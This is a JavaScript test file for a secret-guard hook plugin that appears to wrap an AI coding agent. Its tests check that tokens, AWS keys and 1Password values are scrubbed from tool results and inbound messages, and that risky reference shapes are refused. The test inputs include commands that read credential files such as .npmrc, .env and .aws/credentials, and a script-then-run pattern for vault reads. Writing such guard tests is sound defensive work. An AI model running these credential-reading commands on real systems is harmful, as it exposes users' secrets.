import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { delimiter, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';
import { detections, optionalDetections } from './detector.js';
import { configure as configurePlugin, register, testState, tokenize } from './hooks.js';
import { sha256 } from './sha256.js';
import { resolveReference } from './hooks.js';
import { opReadArgv, opReferencesIn, opValueFrom } from './op-resolve.js';
import { appendEvent, buildEvent, deriveAggregates, journalSnapshot, promotionStatus, recordDisposition } from './journal.js';
import { locateReplacements } from './prompt-storage.js';
import { rewriteReferences } from './reference-runtime.js';
import { verdictForBash, verdictForPath } from './secret-read-policy.js';
import { classifyOutbound } from './outbound-tools.js';
import { bulkFixtureCounts, runSelftestCase } from './selftest-isolation.mjs';

const configure = (options = {}) => configurePlugin({ ...options, chatToolPrefix: 'mcp__atrium__,mcp__plugin_atrium_atrium__' });
configure();
const corpus = JSON.parse(readFileSync(new URL('./fixtures/secret-guard-corpus.json', import.meta.url), 'utf8'));

const hooks = []; const logs = []; const calls = [];
const configDir = '/tmp/wt-secret-guard-config';
const projectDir = '/tmp/wt-secret-guard-project';
const sessionId = 'session-fixture';
const historyPath = `${configDir}/history.jsonl`;
const transcriptPath = `${configDir}/projects/-tmp-wt-secret-guard-project/${sessionId}.jsonl`;
let nextInode = 1;
const files = new Map([
  ['/tmp/wt-secret-guard-file', { text: "file-secret value with ' quote\nsecond-file-secret", mode: 0o600, inode: nextInode++ }],
]);
const journalFiles = new Map();
const bashEnvironment = (...prefixes) => ({
  ...process.env,
  PATH: [...prefixes, ...(process.platform === 'win32' ? [process.env.PATH] : ['/usr/bin:/bin'])].filter(Boolean).join(delimiter),
});
// Test values by NAME. secret:env is disabled (round 16: Claude Code refuses a hooks module whose
// `$.env.get` takes a non-literal name), so the locks that used `secret:file:/tmp/wt-env/NAME` as their canonical
// accepted form now use `secret:file:/tmp/wt-env/NAME`, which the mocked filesystem serves from here.
const testEnv = new Map([['GH_TOKEN', 'fixture-gh-token-value'], ['QUOTE_SECRET', "quote ' secret"]]);
const setFile = (path, text, mode = 0o600) => files.set(path, { text, mode, inode: nextInode++ });
const getFile = (path) => files.get(path);
let onSleep;
let onBeforeCompare;
let onBeforeWrite;
let onBeforeWindowsWrite;
const readFile = async (path) => {
  if (typeof path !== 'string') throw new Error('fs.read takes a path string (positional)');
  if (path.startsWith('/tmp/wt-env/') && testEnv.has(path.slice('/tmp/wt-env/'.length))) return testEnv.get(path.slice('/tmp/wt-env/'.length));
  if (!files.has(path)) throw new Error('ENOENT');
  if (Buffer.byteLength(files.get(path).text) > 4 * 1024 * 1024) throw new Error('fs.read rejects files above 4 MiB');
  return files.get(path).text;
};
const $ = {
  ui: { log: async (line) => logs.push(line) },
  fs: {
    read: readFile,
    readFile,
    write: async (path, text) => {
      if (Buffer.byteLength(text) > 4 * 1024 * 1024) throw new Error('fs.write rejects files above 4 MiB');
      journalFiles.set(path, text); calls.push({ capability: 'fs.write', path, value: text });
    },
    stat: async (path) => {
      if (!files.has(path)) { const error = new Error('ENOENT'); error.code = 'ENOENT'; throw error; }
      return { kind: 'file', size: Buffer.byteLength(files.get(path).text), mtimeMs: 0, ino: files.get(path).inode, realPath: path };
    },
  },
  store: { get: async () => ({}), set: async (key, value) => calls.push({ capability: 'store.set', key, value }) },
  process: { run: async (argv, init) => {
    calls.push({ capability: 'process.run', argv });
    if (argv[0] === 'dd') {
      const option = (name) => argv.find((part) => part.startsWith(`${name}=`))?.slice(name.length + 1);
      const inputPath = option('if');
      const outputPath = option('of');
      const offset = Number(option(inputPath ? 'skip' : 'seek'));
      const length = Number(option('count'));
      if (inputPath) {
        if (onBeforeCompare) await onBeforeCompare(inputPath, offset, length);
        return { exitCode: 0, stdout: Buffer.from(getFile(inputPath).text).subarray(offset, offset + length).toString() };
      }
      if (onBeforeWrite) await onBeforeWrite(outputPath, offset, init.stdin);
      const file = getFile(outputPath);
      const before = Buffer.from(file.text);
      const replacement = Buffer.from(init.stdin);
      const afterLength = argv.includes('conv=notrunc') ? Math.max(before.length, offset + replacement.length) : offset + replacement.length;
      const after = Buffer.alloc(afterLength);
      before.copy(after, 0, 0, Math.min(before.length, afterLength));
      replacement.copy(after, offset);
      file.text = after.toString();
      return { exitCode: 0, stdout: '' };
    }
    if (/powershell/i.test(argv[0])) {
      assert.equal(argv[3], '-File', 'PowerShell repair must use -File argv semantics');
      const path = argv[5];
      const offset = Number(argv[6]);
      const length = Number(argv[7]);
      const mode = argv[8];
      const file = getFile(path);
      if (mode === 'read') return { exitCode: 0, stdout: Buffer.from(file.text).subarray(offset, offset + length).toString('base64') };
      if (onBeforeWindowsWrite) await onBeforeWindowsWrite(path, offset);
      const before = Buffer.from(file.text);
      const expected = argv[10] ? Buffer.from(argv[10], 'base64') : null;
      const expectedSize = argv[11] === undefined ? null : Number(argv[11]);
      const expectedPrefix = argv[12] ? Buffer.from(argv[12], 'base64') : null;
      let recordMatches = true;
      if (argv[15]) {
        const recordOffset = Number(argv[13]); const recordLength = Number(argv[14]);
        try {
          const record = JSON.parse(before.subarray(recordOffset, recordOffset + recordLength).toString());
          const carries = (value) => value && typeof value === 'object' && ((value.type === 'tool_use' && value.id === argv[15]) || Object.values(value).some(carries));
          recordMatches = carries(record)
            && (recordOffset === 0 || before[recordOffset - 1] === 10)
            && (recordOffset + recordLength === before.length || before[recordOffset + recordLength] === 10);
        } catch { recordMatches = false; }
      }
      if ((expectedSize !== null && before.length !== expectedSize)
        || (expectedPrefix && !before.subarray(0, expectedPrefix.length).equals(expectedPrefix))
        || (expected && !before.subarray(offset, offset + length).equals(expected)) || !recordMatches) return { exitCode: 3, stdout: '' };
      const replacement = Buffer.from(argv[9], 'base64');
      const after = Buffer.alloc(Math.max(before.length, offset + replacement.length));
      before.copy(after); replacement.copy(after, offset); file.text = after.toString();
      return { exitCode: 0, stdout: '' };
    }
    if (argv[0] === 'node' && /prompt-storage-range\.mjs$/.test(argv[1])) {
      const path = argv[2]; const offset = Number(argv[3]); const length = Number(argv[4]); const inode = argv[5];
      if (argv[6] === 'read') {
        if (onBeforeCompare) await onBeforeCompare(path, offset, length);
        return { exitCode: 0, stdout: Buffer.from(getFile(path).text).subarray(offset, offset + length).toString('base64') };
      }
      if (onBeforeWrite) await onBeforeWrite(path, offset, init.stdin);
      const file = getFile(path); const payload = JSON.parse(init.stdin);
      const expected = Buffer.from(payload.expected, 'base64'); const replacement = Buffer.from(payload.replacement, 'base64');
      const before = Buffer.from(file.text);
      const prefix = payload.prefix ? Buffer.from(payload.prefix, 'base64') : null;
      let recordMatches = true;
      if (payload.toolUseId) {
        try {
          const record = JSON.parse(before.subarray(payload.recordOffset, payload.recordOffset + payload.recordLength).toString());
          const carries = (value) => value && typeof value === 'object' && ((value.type === 'tool_use' && value.id === payload.toolUseId) || Object.values(value).some(carries));
          recordMatches = carries(record)
            && (payload.recordOffset === 0 || before[payload.recordOffset - 1] === 10)
            && (payload.recordOffset + payload.recordLength === before.length || before[payload.recordOffset + payload.recordLength] === 10);
        } catch { recordMatches = false; }
      }
      if (inode && String(file.inode) !== inode) return { exitCode: 2, stdout: '' };
      if (payload.size !== undefined && before.length !== payload.size) return { exitCode: 6, stdout: '' };
      if ((prefix && !before.subarray(0, prefix.length).equals(prefix))
        || !before.subarray(offset, offset + length).equals(expected) || !recordMatches) return { exitCode: 3, stdout: '' };
      const after = Buffer.alloc(Math.max(before.length, offset + replacement.length));
      before.copy(after); replacement.copy(after, offset); file.text = after.toString();
      return { exitCode: 0, stdout: '' };
    }
    if (argv[0] === 'node' && /journal-append\.mjs$/.test(argv[1])) {
      const path = argv[2];
      journalFiles.set(path, `${journalFiles.get(path) ?? ''}${init.stdin}`);
      return { exitCode: 0, stdout: path };
    }
    return { exitCode: 0, stdout: /^op(?:\.exe)?$/.test(argv[0]) ? 'op-fake-value\n' : '' };
  } },
  env: { get: async (name) => ({ CLAUDE_CONFIG_DIR: configDir, HOME: '/tmp/home' })[name] ?? testEnv.get(name) },
  session: { cwd: async () => projectDir, id: async () => sessionId },
  clock: { sleep: async () => { if (onSleep) await onSleep(); }, now: () => 0 },
  plugin: { root: '/opt/wt-secret-guard' },
};
const journalHostFor = (runtime) => ({
  getSalt: () => runtime.store.get('salt'), setSalt: (value) => runtime.store.set('salt', value),
  setDetections: (value) => runtime.store.set('detections', value), getStats: () => runtime.store.get('stats'),
  setStats: (value) => runtime.store.set('stats', value), setLastPublishedAt: (value) => runtime.store.set('lastpublishedat', value),
  fsRead: (path) => runtime.fs.read(path), fsWrite: (path, text) => runtime.fs.write(path, text), fsStat: (path) => runtime.fs.stat(path), processRun: (argv, init) => runtime.process.run(argv, init), pluginRoot: () => runtime.plugin.root, configDir: () => runtime.env.get('CLAUDE_CONFIG_DIR'), home: () => runtime.env.get('HOME'),
  sessionId: () => runtime.session.id(), sessionCwd: () => runtime.session.cwd(), uiLog: (text) => runtime.ui.log(text),
});
const referenceHostFor = (runtime) => ({
  ...journalHostFor(runtime),
  envGet: (name) => runtime.env.get(name),
  processRun: (argv) => runtime.process.run(argv), fsRead: (path) => runtime.fs.read(path), uiLog: (text) => runtime.ui.log(text),
});
register((event, matcher, hook) => hooks.push({ event, matcher: hook ? matcher : undefined, hook: hook ?? matcher }));
const bash = hooks.find((hook) => hook.event === 'tool.call').hook;
const prompt = hooks.find((hook) => hook.event === 'prompt.submit').hook;
const receive = hooks.find((hook) => hook.event === 'session.receive')?.hook;
const context = hooks.find((hook) => hook.event === 'prompt.context')?.hook;
const read = hooks.find((hook) => hook.event === 'tool.call' && hook.matcher?.tool === 'Read').hook;
const notebookRead = hooks.find((hook) => hook.event === 'tool.call' && hook.matcher?.tool === 'NotebookRead').hook;
const mcp = hooks.find((hook) => hook.event === 'tool.call' && hook.matcher?.tool instanceof RegExp).hook;
const hookForTool = (name) => hooks.find((hook) => hook.event === 'tool.call' && hook.matcher?.tool === name)?.hook;
const turnStep = hooks.find((hook) => hook.event === 'turn.step')?.hook;
const assistantRender = hooks.find((hook) => hook.event === 'ui.render' && hook.matcher?.component === 'AssistantMessage')?.hook;
const attachment = hooks.find((hook) => hook.event === 'prompt.attachment')?.hook;
const call = (command, output) => bash($, { tool: 'Bash', command }, async (event) => ({ result: { stdout: output ?? event.command, stderr: '' }, text: output ?? event.command }));
let failures = 0;
class SkipTest extends Error {}
// WT_SELFTEST_SHARD=k/n runs every n-th case starting at k, so n concurrent processes share the CPU-bound run.
// A sweep (a case that checks the side effects of every earlier case) runs in every shard, at its place, so the
// union of the shards still checks every earlier case's side effects.
const [shardIndex, shardCount] = (process.env.WT_SELFTEST_SHARD ?? '0/1').split('/').map(Number);
if (!(shardCount >= 1 && shardIndex >= 0 && shardIndex < shardCount)) throw new Error(`invalid WT_SELFTEST_SHARD: ${process.env.WT_SELFTEST_SHARD}`);
let caseCount = 0;
let sweepCount = 0;
async function test(name, fn) { const index = caseCount++; if (index % shardCount === shardIndex) await runCase(name, fn); }
async function sweep(name, fn) { sweepCount += 1; await runCase(name, fn); }
async function runCase(name, fn) { try { await runSelftestCase(name, fn); console.log(`PASS ${name}`); } catch (error) { if (error instanceof SkipTest) console.log(`SKIP ${name}: ${error.message}`); else { failures += 1; console.log(`FAIL ${name}: ${error.message}`); } } }

const github = 'ghp_abcdefghijklmnopqrstuvwxyz0123456789';
const aws = 'AKIA1234567890ABCDEF';
const opFake = 'FAKEKEYFAKEKEYFAKEKEY0123456789';
const exa = '123e4567-e89b-12d3-a456-426614174000';
const brave = `BSA${'a1B_'.repeat(7)}`;
await test('inbound known-vendor credential is withheld with a visible revocation notice', async () => {
  assert(receive, 'session.receive hook was not registered');
  const input = { origin: { kind: 'peer' }, text: `please inspect ${github}` };
  const received = [];
  const beforeLogs = logs.length;
  const result = await receive($, input, async (event) => { received.push(event); return { queued: true }; });
  assert.equal(result.queued, true);
  assert.equal(received.length, 1);
  assert.equal(received[0].origin, input.origin);
  assert.equal(received[0].text.includes(github), false, 'raw inbound credential reached the session');
  assert.match(received[0].text, /secret:github-classic#/);
  assert.match(received[0].text, /only remedy is revocation/i);
  assert.match(received[0].text, /https:\/\/github\.com\/settings\/tokens/);
  assert.match(received[0].text, /cannot unsend/i);
  assert.equal(logs.slice(beforeLogs).some((line) => line.includes(github)), false);
  assert.equal(logs.length, beforeLogs, 'inbound scrub reached ui.log');
});
await test('ordinary inbound message mentioning key is unchanged and answerable', async () => {
  assert(receive, 'session.receive hook was not registered');
  const input = { origin: { kind: 'bridge' }, text: 'Which key opens the storage room?' };
  const received = [];
  const beforeLogs = logs.length;
  const outcome = { queued: true };
  const result = await receive($, input, async (event) => { received.push(event); return outcome; });
  assert.deepEqual(received, [input]);
  assert.equal(result, outcome);
  assert.equal(logs.length, beforeLogs);
});
await test('does not register an inert user-tier prompt.context guard', async () => { assert.equal(context, undefined); });
await test('sha256 known answer', async () => { assert.equal(sha256('abc'), 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad'); });
await test('shared corpus contains the 47 SR Cloud verdicts plus review locks and no local workspace path', async () => {
  assert.equal(corpus.denyCommands.length, 52);
  assert.equal(JSON.stringify(corpus).includes('/home/'), false);
});
await test('shared detector corpus characterizes built-in and optional cases', async () => {
  for (const fixture of corpus.detections) assert.equal(detections(fixture.text)[0]?.kind ?? null, fixture.kind, fixture.name);
  for (const fixture of corpus.optionalDetections) assert.equal(optionalDetections(fixture.text, fixture.options)[0]?.kind ?? null, fixture.kind, fixture.name);
});
await test('token format is stable for a repeated value', async () => {
  const value = 'fixture-token-format-value';
  const first = tokenize('fixture', value);
  assert.match(first, /^secret:fixture#[a-f0-9]{6}$/);
  assert.equal(tokenize('another-kind', value), first);
});
await test('op resolver pure helpers cover defaults, account selection, deduplication and empty output', async () => {
  assert.deepEqual(opReadArgv('op://vault/item/field'), ['op', 'read', 'op://vault/item/field']);
  assert.deepEqual(opReadArgv('op://vault/item/field', 'team', ''), ['op', 'read', '--account', 'team', 'op://vault/item/field']);
  assert.deepEqual(opReferencesIn('echo op://vault/item/field op://vault/item/field secret:1p:other/item/password'), [
    'op://vault/item/field',
    'op://other/item/password',
  ]);
  assert.deepEqual(opReferencesIn(null), []);
  assert.equal(opValueFrom({ exitCode: 0, stdout: 'value\r\n' }), 'value');
  // Fail closed: a result that does not say it succeeded carries no value (round 14).
  assert.equal(opValueFrom({ stdout: 'value\r\n' }), '');
  assert.equal(opValueFrom(), '');
});
await test('output scrub and distinct tokens', async () => { const result = await call('x', `${github}\n${aws}`); assert(!JSON.stringify(result).includes(github)); assert(!JSON.stringify(result).includes(aws)); const entries = [...testState().values()]; assert(entries.some((entry) => entry.kind === 'github-classic')); assert(entries.some((entry) => entry.kind === 'aws-access-key')); });
await test('plain-line op credential output is scrubbed', async () => { const result = await call('op item get example --fields credential', `credential: ${opFake}`); assert.equal(JSON.stringify(result).includes(opFake), false); assert.match(result.text, /secret:op-output#/); });
const concealedJson = (value) => JSON.stringify({ id: 'credential', label: 'credential', type: 'CONCEALED', value, padding: 'x'.repeat(100) }, null, 2);
await test('complete concealed JSON output is scrubbed', async () => {
  // A value of its own: opFake is already held under another kind by an earlier lock.
  const completeFake = 'COMPLETECONCEALEDFAKE0123456789';
  const concealed = concealedJson(completeFake);
  const result = await call('op item get example --fields credential --format json', concealed);
  assert.equal(JSON.stringify(result).includes(completeFake), false, 'concealed JSON value reached the tool result');
  assert.match(result.text, /secret:op-json-concealed#/);
});
await test('truncated concealed JSON output is scrubbed', async () => {
  const value = 'TRUNCATEDFAKEKEYFAKEKEY0123456789';
  const concealed = concealedJson(value);
  const truncated = concealed.slice(0, concealed.indexOf(value) + value.length + 1);
  const result = await call('op.exe item get example --fields label=credential --format json 2>&1 | head -c 120', truncated);
  assert.equal(JSON.stringify(result).includes(value), false, 'truncated concealed JSON value reached the tool result');
});
await test('stderr-prefixed concealed JSON output is scrubbed', async () => {
  const value = 'PREFIXEDFAKEKEYFAKEKEY0123456789';
  const concealed = concealedJson(value);
  const result = await call('op.exe item get example --fields label=credential --format json 2>&1', `warning: fake diagnostic\n${concealed}`);
  assert.equal(JSON.stringify(result).includes(value), false, 'stderr-prefixed concealed JSON value reached the tool result');
});
await test('trailing-line concealed JSON output is scrubbed', async () => {
  const value = 'TRAILINGFAKEKEYFAKEKEY0123456789';
  const concealed = concealedJson(value);
  const result = await call('op.exe item get example --fields label=credential --format json; echo EXIT=$?', `${concealed}\nEXIT=0`);
  assert.equal(JSON.stringify(result).includes(value), false, 'trailing-line concealed JSON value reached the tool result');
});
await test('concealed JSON escaped values are decoded while serialized bytes are scrubbed', async () => {
  const escapedFake = 'ESCAPEDFAKEESCAPEDFAKE0123456789"\\suffix';
  const escaped = await call('op item get example --format json', JSON.stringify({ type: 'CONCEALED', value: escapedFake }, null, 2));
  assert.equal(escaped.text.includes(JSON.stringify(escapedFake).slice(1, -1)), false, 'escaped concealed JSON value reached the tool result');
  assert([...testState().values()].some((entry) => entry.kind === 'op-json-concealed' && entry.value === escapedFake));
});
await test('ordinary JSON values are not scrubbed', async () => {
  const ordinary = '{"label":"status","value":"ready"}';
  assert.equal((await call('tool --json', ordinary)).text, ordinary);
});
await test('malformed concealed JSON does not throw and scrubs its value', async () => {
  const malformed = '{"type":"CONCEALED","value":"MALFORMEDFAKEKEY0123456789"';
  const result = await call('op item get example --format json', malformed);
  assert.equal(result.text.includes('MALFORMEDFAKEKEY0123456789'), false, 'malformed concealed JSON value reached the tool result');
  const imprecise = '{"type":"CONCEALED","value":IMPRECISEFAKEKEY0123456789';
  const failSafe = await call('op item get example --format json', imprecise);
  assert.equal(failSafe.text.includes('IMPRECISEFAKEKEY0123456789'), false, 'imprecise concealed JSON fragment reached the tool result');
});
await test('token round-trip binds decoded data without inserting raw shell source', async () => { const [token, entry] = [...testState()][0]; let received; await bash($, { tool: 'Bash', command: `printf %s ${token}` }, async (event) => { received = event.command; return { text: 'ok' }; }); assert.equal(received.includes(entry.value), false); assert.match(received, /base64 --decode/); assert.equal(spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout, entry.value); });
// Round 12: an op:// reference is prefetched once and BOUND into the command as data; the command
// itself never runs `op`. These helpers read the command part of a rewrite and the prefetch argv.
const commandPart = (rewritten) => rewritten.split(/readonly __wt_secret_\d+; /).at(-1);
const prefetchArgv = async (command) => {
  const argvs = [];
  const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) argvs.push(argv); return $.process.run(argv, init); } } };
  let received;
  const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
  return { received, argvs, result };
};
await test('echo-append of a whole-word 1Password reference runs unchanged without a vault read', async () => {
  const reference = 'op' + '://Private/item/credential';
  const command = `echo '${reference}' >> ~/.profile.secrets.perso.tpl`;
  const { received, argvs, result } = await prefetchArgv(command);
  assert.equal(result?.deny, undefined);
  assert.equal(received, command);
  assert.deepEqual(argvs, []);
});
await test('echo-append of the card command runs unchanged without a vault read when it is the sole command', async () => {
  const reference = 'op' + '://Private/item/credential';
  const command = `echo 'export DEEPSEEK_API_KEY="${reference}"' >> ~/.profile.secrets.perso.tpl`;
  const { received, argvs, result } = await prefetchArgv(command);
  assert.equal(result?.deny, undefined);
  assert.equal(received, command);
  assert.deepEqual(argvs, []);
});
// A reference that is not the whole quoted word keeps develop's refusal as soon as anything else
// shares the command: that part could run the file, which would resolve it with no mask.
for (const [shape, template] of [
  ['echo-append of the literal op-read template', (reference) => `echo 'export DEEPSEEK_API_KEY=""$(op read --account 'my.1password.com' '${reference}')""' >> ~/.profile.secrets.perso.tpl`],
  ['an op read line written into a script that is then run', (reference) => `echo 'op read ${reference}' > /tmp/r.sh; bash /tmp/r.sh`],
  ['an op read line written into a script that is then run after &&', (reference) => `echo 'op read ${reference}' > /tmp/r.sh && sh /tmp/r.sh`],
]) {
  await test(`${shape} is refused without a vault read, as on develop`, async () => {
    const { argvs, result } = await prefetchArgv(template('op' + '://Private/item/credential'));
    assert.ok(result?.deny, 'the command was not refused');
    assert.deepEqual(argvs, []);
  });
}
await test('op reference rewrite with shell quoting', async () => { const { received, argvs, result } = await prefetchArgv('echo "op://Private/O\'Brien/token"'); assert.equal(commandPart(received), 'echo "${__wt_secret_0}"'); assert.deepEqual(argvs.at(-1), ['op', 'read', "op://Private/O'Brien/token"], 'the quote in the reference did not reach the prefetch argv intact'); assert.equal(spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout, 'op-fake-value\n'); assert.equal((result.context ?? []).filter((note) => /wt-secret-guard: rewrote/.test(note)).length, 1); assert.doesNotMatch(result.text, /wt-secret-guard: rewrote/); });
await test('op reference rewrite carries --account when the opAccount option is set', async () => { const { configure } = await import('./hooks.js'); configure({ opAccount: "my.1password.com" }); const withAccount = await prefetchArgv('echo op://Private/item/field-account'); configure({}); assert.deepEqual(withAccount.argvs.at(-1), ['op', 'read', '--account', 'my.1password.com', 'op://Private/item/field-account']); assert.equal(commandPart(withAccount.received), 'echo "${__wt_secret_0}"'); const plain = await prefetchArgv('echo op://Private/item/field-plain'); assert.deepEqual(plain.argvs.at(-1), ['op', 'read', 'op://Private/item/field-plain']); });
await test('a value resolved through op:// is scrubbed from the result even when it matches no pattern', async () => { const result = await bash($, { tool: 'Bash', command: 'echo op://Private/item/pw' }, async () => ({ result: { stdout: 'op-fake-value\n', stderr: '' }, text: 'op-fake-value\n' })); assert(!JSON.stringify(result).includes('op-fake-value')); assert(/secret:onepassword#/.test(result.text)); assert(calls.some((call) => call.capability === 'process.run' && call.argv[0] === 'op' && call.argv[1] === 'read')); });
await test('double-quoted op reference rewrites with exactly one level of quoting', async () => { const { received } = await prefetchArgv('export K="op://Private/item/field-dq"; printf %s "$K"'); assert.equal(commandPart(received), 'export K="${__wt_secret_0}"; printf %s "$K"'); assert.equal(spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout, 'op-fake-value'); });
await test('single-quoted op reference rewrites with exactly one level of quoting', async () => { const { received } = await prefetchArgv("echo 'op://Private/item/field-sq'"); assert.equal(commandPart(received), 'echo "${__wt_secret_0}"'); assert.equal(spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout, 'op-fake-value\n'); });
const assertSkippedWhilePlainRewrites = async (command) => {
  let skipped; let plain;
  await bash($, { tool: 'Bash', command }, async (event) => { skipped = event.command; return { text: 'ok' }; });
  await bash($, { tool: 'Bash', command: 'echo op://Private/item/field' }, async (event) => { plain = event.command; return { text: 'ok' }; });
  assert.equal(skipped, command);
  assert.equal(commandPart(plain), 'echo "${__wt_secret_0}"');
};
await test('op reference written to a tpl file is left literal', async () => { const command = "printf '%s\\n' 'op://Private/item/field' > /tmp/profile.tpl"; const { received, argvs, result } = await prefetchArgv(command); assert.equal(result?.deny, undefined); assert.equal(received, command); assert.deepEqual(argvs, []); });
await test('V30 a heredoc that MENTIONS a reference triggers no op call and passes untouched', async () => {
  // Decision (round 8 addendum): a heredoc body is not a context the guard expands. It cannot tell
  // "inject this secret into a file" from "write a doc, a test or a brief that mentions a
  // reference" - three real 1Password prompts in one night came from the second - and the first is
  // exactly the path that writes a secret to disk. Injection into files belongs to `op inject`.
  const token = tokenize('fixture', 'heredoc-token-value');
  const references = ['op://Private/heredoc/field', 'secret:file:/tmp/wt-env/GH_TOKEN', 'secret:file:/tmp/wt-secret-guard-file', token];
  const shapes = [];
  for (const reference of references) {
    shapes.push(`cat <<EOF\n${reference}\nEOF`, `cat <<'EOF'\n${reference}\nEOF`, `cat <<"EOF"\n${reference}\nEOF`, `cat > /tmp/brief.md <<EOF\nSee ${reference} for details.\nEOF`);
  }
  shapes.push('cat <<EOF\nop read op://Private/heredoc/field\nEOF');
  for (const command of shapes) {
    const spawned = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(result?.deny, undefined, `a heredoc mentioning a reference was refused: ${JSON.stringify(command)} -> ${result?.deny}`);
    assert.equal(received, command, `a heredoc mentioning a reference was rewritten: ${JSON.stringify(command)}`);
    assert.equal(spawned.length, 0, `a heredoc mentioning a reference spawned op: ${JSON.stringify(command)}`);
  }
  // The same reference OUTSIDE the heredoc, on the command line, is still ours.
  const mixed = "printf %s 'op://Private/heredoc/field'; cat <<EOF\nop://Private/heredoc/field\nEOF";
  let rewritten;
  await bash($, { tool: 'Bash', command: mixed }, async (event) => { rewritten = event.command; return { text: 'ok' }; });
  assert.equal(commandPart(rewritten), 'printf %s "${__wt_secret_0}"; cat <<EOF\nop://Private/heredoc/field\nEOF', 'the command-line reference was not expanded, or the heredoc one was');
});
await test('op reference in a sed search pattern is left literal', async () => { await assertSkippedWhilePlainRewrites("sed -n '/op:\\/\\/Private\\/item\\/field/p' /tmp/input"); });
await test('op reference inside a larger quoted string is left literal', async () => { let executed = false; const result = await bash($, { tool: 'Bash', command: "printf '%s\\n' 'prefix op://Private/item/field suffix'" }, async () => { executed = true; return {}; }); assert.equal(executed, false); assert.match(result.deny, /refused/i); });
await test('already substituted op reference is not rewritten again', async () => {
  // Round 12: the literal form's `op` becomes a printer of the bound value, and its reference is NOT
  // expanded a second time inside it.
  const { received, argvs } = await prefetchArgv("echo \"$(op read 'op://Private/item/field-sub')\"");
  assert.match(received, /echo "\$\(__wt_op_0 read 'op:\/\/Private\/item\/field-sub'\)"$/);
  assert.equal((received.match(/readonly __wt_secret_/g) ?? []).length, 1, 'the reference was bound twice');
  assert.equal(argvs.length, 1, 'the reference was not prefetched exactly once');
  assert.equal(spawnSync('bash', ['-c', received], { encoding: 'utf8' }).stdout, 'op-fake-value\n');
});
await test('env reference is refused: secret:env is disabled, and the command never runs', async () => {
  let received;
  const result = await bash($, { tool: 'Bash', command: 'echo secret:env:GH_TOKEN' }, async (event) => { received = event.command; return { text: 'ok' }; });
  assert.equal(received, undefined, 'a secret:env command ran');
  assert.match(result?.deny ?? '', /secret:env is disabled/);
});
await test('file reference rewrite binds encoded data and tokenises its content before Bash runs', async () => { const value = "file-secret value with ' quote\nsecond-file-secret"; let received; const result = await bash($, { tool: 'Bash', command: 'echo secret:file:/tmp/wt-secret-guard-file' }, async (event) => { received = event.command; return { text: value }; }); assert.equal(received.includes(value), false); assert.match(received, /base64 --decode/); assert(!JSON.stringify(result).includes(value)); assert.match(result.text, /secret:file#/); });
await test('file reference line selection binds and tokenises only that line', async () => { let received; const result = await bash($, { tool: 'Bash', command: 'echo secret:file:/tmp/wt-secret-guard-file#2' }, async (event) => { received = event.command; return { text: 'second-file-secret' }; }); assert.equal(received.includes('second-file-secret'), false); assert.match(received, /base64 --decode/); assert(!JSON.stringify(result).includes('second-file-secret')); assert.match(result.text, /secret:file#/); });
await test('missing file reference is refused and logs no path or value', async () => { let executed = false; const result = await bash($, { tool: 'Bash', command: 'cat secret:file:/tmp/wt-secret-guard-missing' }, async () => { executed = true; return { text: 'failed' }; }); assert.equal(executed, false); assert.match(result.deny, /refused/i); assert(logs.some((line) => line === 'wt-secret-guard: file reference unavailable (1 reference)')); assert(logs.every((line) => !line.includes('/tmp/wt-secret-guard-missing'))); });
await test('Read result scrub publishes tokens without treating its path as a secret', async () => { const value = 'read-result-secret'; const result = await read($, { tool: 'Read', file_path: '/tmp/not-a-secret' }, async (event) => ({ ...event, text: `password = ${value}` })); assert(!JSON.stringify(result).includes(value)); assert.equal(result.file_path, '/tmp/not-a-secret'); assert.match(result.text, /secret:assignment#/); });
await test('MCP result scrub tokenises inbound sensitive text without rewriting its input', async () => { const value = 'mcp-result-secret'; const event = { tool: 'mcp__atrium__read_message', query: 'clean control' }; const result = await mcp($, event, async (received) => ({ ...received, text: `token = ${value}` })); assert(!JSON.stringify(result).includes(value)); assert.equal(result.tool, event.tool); assert.equal(result.query, event.query); assert.match(result.text, /secret:assignment#/); });
await test('Bash secret-file reads warn and execute in measurement mode', async () => {
  const command = corpus.denyCommands.find((fixture) => fixture.verdict)?.command;
  let received;
  const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event; return { text: 'fixture file contents' }; });
  assert.equal(received.command, command);
  assert.equal(result.deny, undefined);
  assert.equal(result.text, 'fixture file contents'); assert.match(result.context?.at(-1) ?? '', /WOULD BLOCK; executed in measurement mode/);
});
await test('all SR Cloud and review rows retain their recorded verdicts', async () => {
  for (const fixture of corpus.denyCommands) assert.equal(verdictForBash(fixture.command).verdict, fixture.verdict, fixture.command);
});
await test('Bash policy evaluates the byte-identical original before reference rewrites', async () => {
  // (round 12: no unquoted tilde beside our forms, so the path is written with "$HOME")
  const command = 'cat "$HOME/.npmrc" && echo op://Private/item/field';
  let received;
  const result = await bash($, { tool: 'Bash', command, tool_use_id: 'tool-order' }, async (event) => { received = event.command; return { text: 'ok' }; });
  assert.equal(received?.includes('__wt_secret_0'), true, 'the reference was not rewritten');
  assert.equal(result.text, 'ok'); assert.match(result.context?.at(-1) ?? '', /WOULD BLOCK; executed in measurement mode/);
});
await test('Read and NotebookRead guarded paths warn but still execute', async () => {
  for (const [hook, event] of [[read, { tool: 'Read', file_path: '/tmp/.env' }], [notebookRead, { tool: 'NotebookRead', notebook_path: '/tmp/.aws/credentials' }]]) {
    let executed = false;
    const result = await hook($, event, async () => { executed = true; return { text: 'contents' }; });
    assert.equal(executed, true);
    assert.equal(result.text, 'contents'); assert.match(result.context?.at(-1) ?? '', /WOULD BLOCK; executed in measurement mode/);
  }
});
await test('malformed read events fail open after a value-free evaluation', async () => {
